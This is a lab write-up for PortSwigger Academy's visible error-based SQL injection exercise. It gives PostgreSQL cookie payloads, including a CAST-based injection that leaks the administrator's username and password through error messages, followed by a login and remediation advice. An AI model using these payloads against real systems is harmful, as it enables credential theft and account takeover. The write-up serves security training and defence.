# Lab: Visible error-based SQL injection
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-error-based-sql-injection/sql-injection/blind/lab-sql-injection-visible-error-based)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (Visible Error-based)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection

---

## Lab Description
This lab contains a SQL injection vulnerability in its analytics tracking cookie. The application incorporates the submitted `TrackingId` value directly into a backend query. Although query results are not rendered directly on the page, unhandled database exceptions leak verbose SQL error messages into the HTTP response. By forcing intentional type casting errors in PostgreSQL, we can extract the administrator's credentials directly from the `users` table.

---

> [!IMPORTANT]
> **Database Note (PostgreSQL):**  
> All SQL payloads in this write-up are tailored for **PostgreSQL** (e.g., `CAST(... AS INT)` and `LIMIT 1`). Other database engines such as Oracle, MySQL, or Microsoft SQL Server use different syntax.  
> **How to fingerprint PostgreSQL:** You can quickly confirm a PostgreSQL backend by triggering a syntax or type-casting error (PostgreSQL returns distinctive errors like `ERROR: syntax error at or near...` or `ERROR: invalid input syntax for type integer`), or by checking string concatenation with `||` without `FROM dual` (e.g., `'||(SELECT '')||'`).

---

## 1. Analysis

- **Vulnerable Parameter:** `TrackingId` cookie (sent via `Cookie: TrackingId=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT TrackingId FROM tracking WHERE TrackingId = '<COOKIE_VALUE>';
  ```
- **Detection & Error-based Behavior:**
  - Every request containing the `TrackingId` cookie triggers a backend database lookup.
  - Rather than suppressing database failures, the application reflects verbose PostgreSQL error messages directly onto the page.

By forcing PostgreSQL to cast a string query result into an integer (`CAST((SELECT ...) AS INT)`), the database throws a type conversion error that leaks the exact string value right inside the error message. This lets us read sensitive data in a single request instead of brute-forcing character by character.

---

## 2. Exploitation

### Step 1: Verifying the injection point & confirming the Boolean Oracle
First, we test standard true and false conditions to see whether the application reflects query results through different page content.

- **Testing TRUE condition:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+1=1--+-; session=...
  ```

  ![Step 1](images/step1_1.png)

- **Testing FALSE condition:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+1=2--+-; session=...
  ```


![Step 1](images/step1_2.png)

  - **Result:** Both query responses return HTTP 200, and there is no difference between them. Therefore, we cannot use Boolean conditions to exploit this vulnerability.

---


### Step 2: Verifying whether the server returns visible SQL errors
Because standard Boolean payloads produce identical HTTP 200 responses, we shift to an error-based method. By adding a single `'` to the query to break the structure, we can test whether the database returns error messages in the response.

  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'; session=...
  ```
  - **Result:** Returns `500 Internal Server Error` with the error message: `"Unterminated string literal started at position 39 in SQL SELECT * FROM tracking WHERE id = 'xyz''"`.

  ![Step 2](images/step2.png)

$\Rightarrow$ This confirms that the `TrackingId` cookie is concatenated directly into the backend query without sanitization. Because unhandled SQL exceptions expose detailed error messages, we can use this error state to exploit.

---
### Step 3: Determining the `administrator` account and its `password`
Because the server returns detailed SQL error messages to the web interface, we can use `CAST` to trigger a type conversion error and make the server leak credentials directly. Note that the backend truncates long `TrackingId` cookie values, so a full `WHERE username='administrator'` filter would get cut off and cause syntax errors. Instead, we keep the payload compact by using `LIMIT 1` to pull the first row directly.

- **Determining the `administrator` account:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId='+OR+1=CAST((SELECT+username+FROM+users+LIMIT+1)+AS+INT)--+-; session=...
  ```
  - **Result:** Returns `500 Internal Server Error` with a message containing the username `administrator`, confirming that the first row in the `users` table belongs to the administrator account.

  ![Step 3](images/step3_1.png)

- **Determining the password:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId='+OR+1=CAST((SELECT+password+FROM+users+LIMIT+1)+AS+INT)--+-; session=...
  ```
  - **Result:** Returns `500 Internal Server Error` with a message revealing the administrator's password: `pqfhfndf0juuev5p0arx`.

  ![Step 3](images/step3_2.png)

### Step 4: Logging in as the administrator
With the extracted password `pqfhfndf0juuev5p0arx`:
1. Navigate to the `/login` endpoint.
2. Submit the username `administrator` alongside the recovered password.
3. The application authenticates our session with administrative privileges, and the lab banner updates to **Solved**.

![Step 4](images/step4.png)

---

## 3. Impact
- **Sensitive Data Exfiltration:** Even without in-band output or any difference between TRUE/FALSE boolean logic, an attacker can extract confidential information based on triggered database errors.
- **Administrative Account Compromise:** By retrieving password hashes or plaintext credentials from the database, attackers can gain full unauthorized control over the web application.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Bind all user input using query parameters instead of joining strings directly into SQL queries. This rule applies to cookies and HTTP headers just as much as form fields, ensuring the database treats incoming data strictly as literal values rather than executable commands.
- **Strict Input Validation:** Enforce an allowlist or regex format check on the `TrackingId` cookie to drop malformed requests containing unexpected characters before they reach the database.
- **Principle of Least Privilege:** Restrict the web application database account to only the tables it requires. An analytics tracking feature should never have read access to sensitive tables like `users`.
